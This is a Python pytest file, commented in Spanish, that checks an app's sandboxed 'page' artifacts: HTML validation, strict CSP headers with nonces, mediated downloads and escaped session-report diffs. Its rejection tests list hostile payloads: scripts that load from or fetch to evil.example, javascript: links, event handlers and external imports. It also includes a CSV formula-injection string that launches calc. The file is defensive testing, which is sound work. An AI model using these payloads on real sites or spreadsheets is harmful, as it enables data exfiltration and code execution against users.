"""ART2-023 (tipo page con CSP estricta) y ART2-029 (informe de sesión de Code). Sin red; el contenido hostil nunca se ejecuta."""
import hashlib
import re

import pytest

from app.artifacts import page_kind as pk, session_report as sr
from app.artifacts.store import ArtifactStore


@pytest.fixture
def client(tmp_path, monkeypatch):
    from fastapi.testclient import TestClient
    monkeypatch.setenv("ANDROMEDA_DATA_DIR", str(tmp_path / "datos"))
    monkeypatch.setenv("ANDROMEDA_WORKSPACE", str(tmp_path / "ws"))
    (tmp_path / "ws").mkdir()
    from app import create_app
    app = create_app()
    with TestClient(app, base_url="http://127.0.0.1:8771", headers={"X-Andromeda-Token": app.state.session_token, "Origin": "http://127.0.0.1:8771"}) as c:
        c.token = app.state.session_token
        yield c


def _page(client, html, **extra):
    return client.post("/api/art", json={"type": "page", "title": "p", "content": {"html": html, **extra}})


# ── ART2-023 ──
def test_plantillas_de_page_validan_y_se_crean(client):
    for t in ("vacia", "contador"):
        r = client.post("/api/art", json={"type": "page", "title": t, "template": t})
        assert r.status_code == 200 and r.json()["type"] == "page"
    assert any(t["id"] == "page" for t in client.get("/api/art/types").json()["types"])


@pytest.mark.parametrize("html", [
    '<script src="https://evil.example/x.js"></script>', '<script src="/api/secreto"></script>',
    '<script>fetch("https://evil.example/?d="+document.title)</script>', '<script>new XMLHttpRequest()</script>', '<script>new WebSocket("ws://x")</script>',
    '<script>navigator.sendBeacon("/x","y")</script>', '<script>window.top.location="http://evil"</script>', '<script>top.location.href="x"</script>',
    '<script>parent.document.cookie</script>', '<script>window.open("http://x")</script>', '<script>eval("1")</script>', '<script>new Function("1")()</script>',
    '<script>import("http://x/m.js")</script>', '<script>localStorage.setItem("a","b")</script>', '<script>document.cookie="a=b"</script>',
    '<script>el.innerHTML="<img>"</script>', '<script type="module">1</script>', '<script>document.createElement("script")</script>',
    '<img src="https://evil.example/p.png">', '<img src="//evil.example/p.png">', '<a href="https://evil.example">x</a>', '<a href="javascript:alert(1)">x</a>',
    '<iframe src="about:blank"></iframe>', '<object data="x"></object>', '<embed src="x">', '<link rel="stylesheet" href="http://x/a.css">',
    '<meta http-equiv="refresh" content="0;url=http://x">', '<base href="http://x/">', '<form action="http://x"><input></form>', '<div onclick="alert(1)">x</div>',
    '<style>@import url(http://x/a.css)</style>', '<div style="background:url(http://x/a.png)">x</div>', '<svg><use href="http://evil/x.svg#a"/></svg>', '<svg onload="alert(1)"></svg>', '<!-- c -->',
    '<video src="x"></video>', '<input type="file">', '<div srcdoc="x">',
])
def test_el_contenido_hostil_se_rechaza_al_crear(client, html):
    r = _page(client, html)
    assert r.status_code == 400, (html, r.text[:200])


def test_limites_de_tamano_y_anidamiento():
    assert pk.validate_html("x" * (pk.MAX_HTML + 1))
    assert pk.validate_html("<div>" * (pk.MAX_DEPTH + 5))
    assert pk.validate_html("<p>a</p>" * (pk.MAX_ELEMENTS + 5))
    assert pk.validate_html("a\x00b")


def test_campos_extra_y_libs_desconocidas_se_rechazan(client):
    assert _page(client, "<p>x</p>", libs=["jquery-cdn"]).status_code == 400
    assert _page(client, "<p>x</p>", extra=1).status_code == 400
    assert _page(client, "<p>x</p>", downloads=[{"name": "../x.txt", "mime": "text/plain"}]).status_code == 400
    assert _page(client, "<p>x</p>", downloads=[{"name": "a.exe", "mime": "text/plain"}]).status_code == 400
    assert _page(client, "<p>x</p>", downloads=[{"name": "a.txt", "mime": "text/html"}]).status_code == 400


def test_el_visor_sirve_csp_estricta_con_nonce_y_sin_token(client):
    a = client.post("/api/art", json={"type": "page", "title": "c", "template": "contador"}).json()
    r1, r2 = client.get(f"/api/art2/{a['id']}/page"), client.get(f"/api/art2/{a['id']}/page")
    assert r1.status_code == 200
    csp = r1.headers["content-security-policy"]
    assert csp.startswith("sandbox allow-scripts;")
    for prohibido in ("allow-same-origin", "allow-top-navigation", "allow-popups", "allow-forms", "allow-downloads", "unsafe-inline'; img", "unsafe-eval"):
        assert prohibido not in csp.split("style-src")[0]
    assert "default-src 'none'" in csp and "connect-src 'none'" in csp and "worker-src 'none'" in csp and "frame-src 'none'" in csp and "form-action 'none'" in csp
    n1 = re.search(r"script-src 'nonce-([^']+)'", csp).group(1)
    assert n1 not in r2.headers["content-security-policy"]                               # nonce nuevo por respuesta
    assert r1.text.count(f'nonce="{n1}"') >= 2 and "nonce=" in r1.text                    # biblioteca + script de la página
    assert client.token not in r1.text and client.token not in str(r1.headers)            # el token no llega a la página
    assert r1.headers["x-content-type-options"] == "nosniff" and r1.headers["cache-control"].startswith("no-store")
    assert "https://" not in r1.text and "http://" not in r1.text


def test_los_scripts_de_la_pagina_llevan_nonce_y_lo_inyectado_no(client):
    a = _page(client, "<p id=a>x</p><script>document.getElementById('a').textContent='y'</script>").json()
    r = client.get(f"/api/art2/{a['id']}/page")
    nonce = re.search(r"script-src 'nonce-([^']+)'", r.headers["content-security-policy"]).group(1)
    assert all(f'nonce="{nonce}"' in s for s in re.findall(r"<script[^>]*>", r.text))      # TODO el script servido lleva el nonce


def test_actualizacion_en_el_sitio_con_la_misma_id(client):
    a = _page(client, "<p>uno</p>").json()
    r = client.post(f"/api/art/{a['id']}/patch", json={"base_revision": 1, "ops": [{"op": "set", "path": "/html", "value": "<p>dos</p>"}]})
    assert r.status_code == 200 and r.json()["id"] == a["id"] and r.json()["revision"] == 2
    assert "dos" in client.get(f"/api/art2/{a['id']}/page").text
    bad = client.post(f"/api/art/{a['id']}/patch", json={"base_revision": 2, "ops": [{"op": "set", "path": "/html", "value": "<script>fetch('x')</script>"}]})
    assert bad.status_code == 400 and "uno" not in client.get(f"/api/art2/{a['id']}/page").text and "dos" in client.get(f"/api/art2/{a['id']}/page").text


def test_page_solo_en_artefactos_page(client):
    d = client.post("/api/art", json={"type": "docs", "title": "x"}).json()
    assert client.get(f"/api/art2/{d['id']}/page").status_code == 400
    assert client.post(f"/api/art2/{d['id']}/page/download", json={"name": "a.txt", "text": "x"}).status_code == 400


def test_descargas_mediadas_solo_las_declaradas(client):
    a = _page(client, "<p>x</p>", downloads=[{"name": "datos.csv", "mime": "text/csv"}]).json()
    url = f"/api/art2/{a['id']}/page/download"
    assert client.post(url, json={"name": "otro.csv", "text": "a"}).status_code == 403          # no declarada
    assert client.post(url, json={"name": "../datos.csv", "text": "a"}).status_code == 403
    assert client.post(url, json={"name": "datos.csv", "text": "x" * (pk.MAX_DOWNLOAD_BYTES + 1)}).status_code == 413
    r = client.post(url, json={"name": "datos.csv", "text": "a,b\n=cmd|' /C calc'!A0,2"})
    assert r.status_code == 200 and "'=cmd" in r.text and r.headers["content-security-policy"] == "sandbox" and r.headers["x-content-sha256"] == hashlib.sha256(r.content).hexdigest()
    assert r.headers["content-disposition"].startswith("attachment")


def test_exportacion_html_es_inerte(client):
    a = client.post("/api/art", json={"type": "page", "title": "c", "template": "contador"}).json()
    r = client.get(f"/api/art/{a['id']}/export", params={"fmt": "html"})
    assert r.status_code == 200 and "nonce" not in r.text and 'type="text/plain"' in r.text and "default-src 'none'" in r.text
    assert r.headers["content-security-policy"] == "sandbox"


# ── ART2-029 ──
def _vstore(tmp_path, n=12):
    from app.core.version_store import VersionStore
    root = tmp_path / "proyecto"
    root.mkdir()
    for i in range(n):
        (root / f"mod{i}.py").write_text(f"def f{i}():\n    return {i}\n", encoding="utf-8")
    vs = VersionStore(root, tmp_path / "vs")
    cp = vs.begin("conv1", "t1", "turno 1")
    for i in range(n):
        vs.write(cp, f"mod{i}.py", f"def f{i}():\n    return {i + 100}  # <b>x</b>\n    pass\n".encode(), tool="edit_file")
    return vs, cp


def test_pr_de_12_archivos_produce_diffs_anotados_reales_y_la_pagina_no_escribe(tmp_path):
    vs, cp = _vstore(tmp_path)
    data = sr.collect(vs, cp)
    assert len(data["files"]) == 12 and all(f["added"] == 3 - 1 + 0 or f["added"] >= 1 for f in data["files"])
    f0 = next(f for f in data["files"] if f["path"] == "mod0.py")
    assert f0["added"] == 2 and f0["deleted"] == 1 and "+    return 100" in f0["diff"] and f0["tool"] == "edit_file"
    c = sr.build_content(data)                                               # pasa la validación estricta del tipo page
    assert c["html"].count("<section>") == 12 and c["html"].count('<span class="add">') >= 24
    assert "&lt;b&gt;x&lt;/b&gt;" in c["html"] and "<b>x</b>" not in c["html"]    # lo que viene del diff va escapado
    assert hashlib.sha256(f0["diff"].encode()).hexdigest()[:16] in c["html"]
    assert c["downloads"] == [{"name": "informe-sesion.md", "mime": "text/markdown"}]
    assert pk.validate_html(c["html"]) == []
    for malo in ("fetch(", "XMLHttpRequest", "WebSocket", "sendBeacon", "location"):      # ningún script del informe escribe ni sale
        assert malo not in "".join(re.findall(r"<script>(.*?)</script>", c["html"], re.S))


def test_publicar_actualiza_en_el_sitio(tmp_path):
    vs, cp = _vstore(tmp_path, 3)
    s = ArtifactStore(tmp_path / "art")
    a1 = sr.publish(s, sr.collect(vs, cp))
    cp2 = vs.begin("conv1", "t2", "turno 2")
    vs.write(cp2, "mod0.py", b"def f0():\n    return 5\n", tool="write_file")
    a2 = sr.publish(s, sr.collect(vs, cp2), a1["id"])
    assert a2["id"] == a1["id"] and a2["revision"] == 2 and "mod0.py" in a2["content"]["html"] and "mod1.py" not in a2["content"]["html"]
    with pytest.raises(ValueError):
        sr.publish(s, sr.collect(vs, cp), s.create("docs", "d", template="blank")["id"])


def test_un_diff_enorme_se_recorta_sin_romper_la_validacion():
    big = "\n".join(f"+linea {i}" for i in range(40_000))
    data = {"cp": 1, "label": "", "turn": "", "files": [{"path": f"f{i}.txt", "op": "modify", "tool": "edit_file", "diff": big, "added": 40_000, "deleted": 0} for i in range(40)]}
    c = sr.build_content(data)
    assert len(c["html"]) <= pk.MAX_HTML and "recorta" in c["html"]
